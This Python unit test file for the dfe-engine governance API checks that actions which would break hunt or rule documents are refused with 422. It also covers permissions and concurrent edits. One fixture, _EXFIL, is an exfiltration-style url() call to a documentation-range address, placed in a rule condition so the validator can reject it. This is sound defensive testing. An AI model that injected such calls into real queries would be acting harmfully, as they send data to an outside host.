#  Project:      dfe-engine
#  File:         tests/unit/test_api/test_action_hunt_documents_api.py
#  Purpose:      Invoking an action that would break a hunt answers 422 and writes nothing
#  Language:     Python
#
#  License:      BUSL-1.1
#  Copyright:    (c) 2026 HYPERI PTY LIMITED
"""POST /governance/actions/{name}/invoke refuses a hunt document the hunts API refuses.

The hunt runner compiles the deploy repo's hunts directly, so an action is held to
the hunts API's validation. The refusal is 422 ``invalid_document`` with the
validator's message, before any review routing. The address below is in the
documentation range (RFC 5737).
"""

import pytest

from dfe_engine.gitcrud import GitCrud, ResourceNotFoundError, default_registry
from dfe_engine.gitops.repo import GitopsRepo
from dfe_engine.governance import PolicyStore
from tests.support.held_callers import caller_in_group, define_role

_HUNT = {
    "display_name": "Certutil Abuse",
    "cron": "*/5 * * * *",
    "log_buffer": 60,
    "customers": ["org_a"],
    "global_source_table_name": "dfe.main",
    "global_target_table_name": "dfe.detection",
    "rules": [{"rule_name": "certutil"}],
}

_RULE = {
    "rule_id": "certutil",
    "name": "Certutil",
    "severity": "high",
    "source_db": "dfe",
    "source_table": "main",
    "where_clause": "process_name = 'certutil.exe'",
}

_EXFIL = "url('http://203.0.113.9/x', 'JSONEachRow')"


def _wire(app, tmp_path) -> GitCrud:
    app.state.settings.env = "dev"
    crud = GitCrud(GitopsRepo(local_path=str(tmp_path / "deploy"), push=False), default_registry())
    app.state.gitcrud = crud
    app.state.policy_store = PolicyStore(crud)
    crud.put("hunts", "windows_hunt", dict(_HUNT), actor="admin")
    return crud


def _wire_rule(app, tmp_path) -> GitCrud:
    app.state.settings.env = "dev"
    crud = GitCrud(GitopsRepo(local_path=str(tmp_path / "deploy"), push=False), default_registry())
    app.state.gitcrud = crud
    app.state.policy_store = PolicyStore(crud)
    crud.put("rules", "certutil", dict(_RULE), actor="admin")
    return crud


def _define(client, headers, path: str, value) -> None:
    action = {
        "name": "repoint",
        "description": "repoint the hunt",
        "required_action": "action:invoke:repoint",
        "changes": [{"cls": "hunts", "name": "windows_hunt", "path": path, "value": value}],
    }
    created = client.post("/api/v1/governance/admin/actions", json=action, headers=headers)
    assert created.status_code == 201, created.text


def _define_rule(client, headers, path: str, value) -> None:
    action = {
        "name": "retune",
        "description": "retune the rule",
        "required_action": "action:invoke:retune",
        "changes": [{"cls": "rules", "name": "certutil", "path": path, "value": value}],
    }
    created = client.post("/api/v1/governance/admin/actions", json=action, headers=headers)
    assert created.status_code == 201, created.text


@pytest.mark.parametrize("dry_run", [False, True], ids=["invoke", "dry run"])
@pytest.mark.parametrize(
    ("path", "value", "message"),
    [
        ("global_source_table_name", "url('http://203.0.113.9/x', 'CSV')", "is not a table name"),
        ("checkpoint_timestamp_field", "lower(host)", "is not a column name"),
        ("timestamp_field", "lower(host)", "is not a column name"),
    ],
    ids=["source", "timestamp field", "timestamp field, by its other name"],
)
def test_an_action_that_breaks_a_hunt_is_422(
    client, app, admin_headers, tmp_path, path, value, message, dry_run
):
    crud = _wire(app, tmp_path)
    _define(client, admin_headers, path, value)

    resp = client.post(
        "/api/v1/governance/actions/repoint/invoke",
        params={"dry_run": dry_run},
        headers=admin_headers,
    )

    assert resp.status_code == 422, resp.text
    body = resp.json()
    assert body["code"] == "invalid_document"
    assert body["detail"].startswith("hunts/windows_hunt: ")
    assert message in body["detail"]
    assert crud.get("hunts", "windows_hunt") == _HUNT


def test_an_action_that_keeps_the_hunt_valid_is_applied(client, app, admin_headers, tmp_path):
    crud = _wire(app, tmp_path)
    _define(client, admin_headers, "global_source_table_name", "dfe.cisco-ios")

    resp = client.post("/api/v1/governance/actions/repoint/invoke", headers=admin_headers)

    assert resp.status_code == 200, resp.text
    assert crud.get("hunts", "windows_hunt")["global_source_table_name"] == "dfe.cisco-ios"


@pytest.mark.parametrize(
    ("where", "refusal"),
    [
        (_EXFIL, "may not call url()"),
        ("EXISTS(FROM ref.items)", "may not use FROM without a SELECT"),
        ("host = $$web$$", "may not use $ outside quotes"),
    ],
    ids=["a call", "a query without SELECT", "a dollar-quoted string"],
)
def test_an_action_that_breaks_a_rules_condition_is_422(
    client, app, admin_headers, tmp_path, where, refusal
):
    crud = _wire_rule(app, tmp_path)
    _define_rule(client, admin_headers, "where_clause", where)

    resp = client.post("/api/v1/governance/actions/retune/invoke", headers=admin_headers)

    assert resp.status_code == 422, resp.text
    body = resp.json()
    assert body["code"] == "invalid_document"
    assert body["detail"].startswith("rules/certutil: ")
    assert refusal in body["detail"]
    assert crud.get("rules", "certutil") == _RULE


def test_an_action_that_leaves_an_ordinary_condition_is_applied(
    client, app, admin_headers, tmp_path
):
    crud = _wire_rule(app, tmp_path)
    _define_rule(client, admin_headers, "where_clause", "process_name = 'notepad.exe'")

    resp = client.post("/api/v1/governance/actions/retune/invoke", headers=admin_headers)

    assert resp.status_code == 200, resp.text
    assert crud.get("rules", "certutil")["where_clause"] == "process_name = 'notepad.exe'"


_RETARGETS = [
    pytest.param("global_target_table_name", "dfe.alerts", id="the hunt's"),
    pytest.param(
        "rules", [{"rule_name": "certutil", "target_table_name": "alerts"}], id="a rule's"
    ),
]


@pytest.fixture
def stored_rule(app, tmp_path) -> GitCrud:
    """The deploy repo with the hunt and the rule it runs."""
    crud = _wire(app, tmp_path)
    crud.put("rules", "certutil", dict(_RULE), actor="admin")
    return crud


@pytest.mark.parametrize(("path", "value"), _RETARGETS)
def test_an_action_fences_the_results_table_it_moves_a_hunt_to(
    client, admin_headers, stored_rule, results_tables, path, value
):
    results_tables.hold("alerts")
    _define(client, admin_headers, path, value)
    invoke = "/api/v1/governance/actions/repoint/invoke"

    previewed = client.post(invoke, params={"dry_run": True}, headers=admin_headers)
    assert previewed.status_code == 200, previewed.text
    assert results_tables.fenced == []

    resp = client.post(invoke, headers=admin_headers)

    assert resp.status_code == 200, resp.text
    assert results_tables.fenced == [("dfe", "alerts")]


@pytest.mark.parametrize(("path", "value"), _RETARGETS)
def test_an_action_moving_a_hunt_to_a_table_the_runner_cannot_write_to_is_refused(
    client, admin_headers, stored_rule, results_tables, path, value
):
    results_tables.hold("alerts", columns=["rule_id"])
    _define(client, admin_headers, path, value)
    action = client.get("/api/v1/governance/actions/repoint", headers=admin_headers).json()

    validated = client.post(f"{ACTIONS}/validate", json=action, headers=admin_headers).json()
    resp = client.post("/api/v1/governance/actions/repoint/invoke", headers=admin_headers)

    assert any("dfe.alerts lacks the columns" in error for error in validated["errors"])
    assert resp.status_code == 422, resp.text
    assert resp.json()["code"] == "invalid_target"
    assert "dfe.alerts lacks the columns" in resp.json()["detail"]
    assert results_tables.fenced == []
    assert stored_rule.get("hunts", "windows_hunt") == _HUNT


@pytest.mark.parametrize("rules", ["certutil", [3], [{"target_table_name": "alerts"}]])
def test_validating_a_hunt_of_no_known_shape_reports_it(
    client, admin_headers, stored_rule, results_tables, rules
):
    change = {"cls": "hunts", "name": "windows_hunt", "path": "rules", "value": rules}
    action = {"name": "repoint", "changes": [change]}

    resp = client.post(f"{ACTIONS}/validate", json=action, headers=admin_headers)

    assert resp.status_code == 200, resp.text
    assert resp.json()["valid"] is False


def test_an_action_switching_a_hunt_on_fences_its_results_table(
    client, admin_headers, stored_rule, results_tables
):
    """A hunt saved while disabled had no check."""
    results_tables.hold("alerts")
    disabled = {**_HUNT, "enabled": False, "global_target_table_name": "dfe.alerts"}
    stored_rule.put("hunts", "windows_hunt", disabled, actor="admin")
    _define(client, admin_headers, "enabled", True)

    resp = client.post("/api/v1/governance/actions/repoint/invoke", headers=admin_headers)

    assert resp.status_code == 200, resp.text
    assert results_tables.fenced == [("dfe", "alerts")]


def test_an_action_leaving_the_results_table_alone_is_not_held_to_it(
    client, admin_headers, stored_rule, results_tables
):
    results_tables.tables.clear()
    _define(client, admin_headers, "cron", "*/15 * * * *")

    resp = client.post("/api/v1/governance/actions/repoint/invoke", headers=admin_headers)

    assert resp.status_code == 200, resp.text


ACTIONS = "/api/v1/governance/admin/actions"


@pytest.mark.parametrize("path", ["query", "customers", "customer_tenant_ids.org_a"])
def test_an_action_changing_the_orgs_a_hunt_reads_is_not_defined(
    client, app, admin_headers, tmp_path, path
):
    crud = _wire(app, tmp_path)
    change = {"cls": "hunts", "name": "windows_hunt", "path": path, "value": ["org_b"]}

    resp = client.post(ACTIONS, json={"name": "widen", "changes": [change]}, headers=admin_headers)

    assert resp.status_code == 403, resp.text
    assert resp.json()["code"] == "action_forbidden"
    assert crud.list("actions") == []


@pytest.mark.parametrize(
    ("cls", "path", "needs"),
    [
        ("hunts", "cron", "hunt:write"),
        ("rules", "severity", "rule:write"),
        ("sources", "description", "source:write"),
        ("compat_profiles", "description", "source:write"),
        ("meta_schemas", "description", "schema:write"),
        ("library", "description", "library:write"),
        ("infravars", "note", "helmvars:write"),
    ],
)
def test_defining_an_action_needs_write_on_each_class_it_changes(
    app, client, api_settings, tmp_path, cls, path, needs
):
    crud = _wire(app, tmp_path)
    define_role(app, "author", ["governance:*"], scoped=False)
    define_role(app, "author_of_it", ["governance:*", needs], scoped=False)
    without = caller_in_group(app, api_settings, "without", roles=["author"], org_ids=[])
    holding = caller_in_group(app, api_settings, "holding", roles=["author_of_it"], org_ids=[])
    body = {"name": "dial", "changes": [{"cls": cls, "name": "it", "path": path, "value": "x"}]}

    def checked(caller) -> list[str]:
        return caller.post(f"{ACTIONS}/validate", json=body).json()["errors"]

    refused = without.post(ACTIONS, json=body)

    assert refused.status_code == 403, refused.text
    assert crud.list("actions") == []
    assert any(needs in error for error in checked(without))
    assert not any(needs in error for error in checked(holding))
    assert holding.post(ACTIONS, json=body).status_code == 201
    # Replacing the stored definition is held to the same grants.
    assert without.post(ACTIONS, json=body).status_code == 403


def test_an_operator_runs_an_action_without_write_on_what_it_changes(
    app, client, api_settings, admin_headers, tmp_path
):
    crud = _wire(app, tmp_path)
    _define(client, admin_headers, "cron", "*/15 * * * *")
    define_role(app, "repointer", ["action:invoke:repoint"], scoped=False)
    operator = caller_in_group(app, api_settings, "ops", roles=["repointer"], org_ids=[])

    assert operator.post("/api/v1/governance/actions/repoint/invoke").status_code == 200
    assert crud.get("hunts", "windows_hunt")["cron"] == "*/15 * * * *"


def _commits_first(monkeypatch, write) -> None:
    """Make *write* land just ahead of the first commit of an invoke, as another writer's would."""
    real = GitCrud.put_many

    def racing(crud, *args, **kwargs):
        monkeypatch.setattr(GitCrud, "put_many", real)
        write(crud)
        return real(crud, *args, **kwargs)

    monkeypatch.setattr(GitCrud, "put_many", racing)


def test_an_action_keeps_an_edit_committed_while_it_ran(
    client, app, admin_headers, tmp_path, monkeypatch
):
    crud = _wire(app, tmp_path)
    _define(client, admin_headers, "cron", "*/15 * * * *")
    _commits_first(
        monkeypatch,
        lambda gc: gc.put("hunts", "windows_hunt", {**_HUNT, "log_buffer": 90}, actor="operator"),
    )

    resp = client.post("/api/v1/governance/actions/repoint/invoke", headers=admin_headers)

    assert resp.status_code == 200, resp.text
    assert crud.get("hunts", "windows_hunt") == {**_HUNT, "log_buffer": 90, "cron": "*/15 * * * *"}


def test_an_action_checks_the_target_a_commit_moved_while_it_ran(
    client, admin_headers, stored_rule, results_tables, monkeypatch
):
    results_tables.hold("alerts")
    results_tables.hold("narrow", columns=["rule_id"])
    disabled = {**_HUNT, "enabled": False, "global_target_table_name": "dfe.alerts"}
    stored_rule.put("hunts", "windows_hunt", disabled, actor="admin")
    _define(client, admin_headers, "enabled", True)
    moved = {**disabled, "global_target_table_name": "dfe.narrow"}
    _commits_first(monkeypatch, lambda gc: gc.put("hunts", "windows_hunt", moved, actor="operator"))

    resp = client.post("/api/v1/governance/actions/repoint/invoke", headers=admin_headers)

    assert resp.status_code == 422, resp.text
    assert resp.json()["code"] == "invalid_target"
    assert stored_rule.get("hunts", "windows_hunt") == moved


def test_an_action_does_not_bring_back_a_hunt_removed_while_it_ran(
    client, app, admin_headers, tmp_path, monkeypatch
):
    crud = _wire(app, tmp_path)
    _define(client, admin_headers, "cron", "*/15 * * * *")
    _commits_first(monkeypatch, lambda gc: gc.delete("hunts", "windows_hunt", "operator"))

    resp = client.post("/api/v1/governance/actions/repoint/invoke", headers=admin_headers)

    assert (resp.status_code, resp.json()["code"]) == (422, "invalid_document"), resp.text
    with pytest.raises(ResourceNotFoundError):
        crud.get("hunts", "windows_hunt")


def test_a_damaged_target_leaves_its_action_readable_and_reported(
    client, app, admin_headers, tmp_path
):
    crud = _wire(app, tmp_path)
    _define(client, admin_headers, "cron", "*/15 * * * *")
    (crud.repo_path / "config" / "hunts" / "windows_hunt.yaml").write_text("cron: a\ncron: b\n")

    shown = client.get("/api/v1/governance/actions/repoint", headers=admin_headers)
    validated = client.post(f"{ACTIONS}/validate", json=shown.json(), headers=admin_headers)

    assert shown.status_code == 200, shown.text
    assert validated.status_code == 200, validated.text
    assert validated.json()["valid"] is False
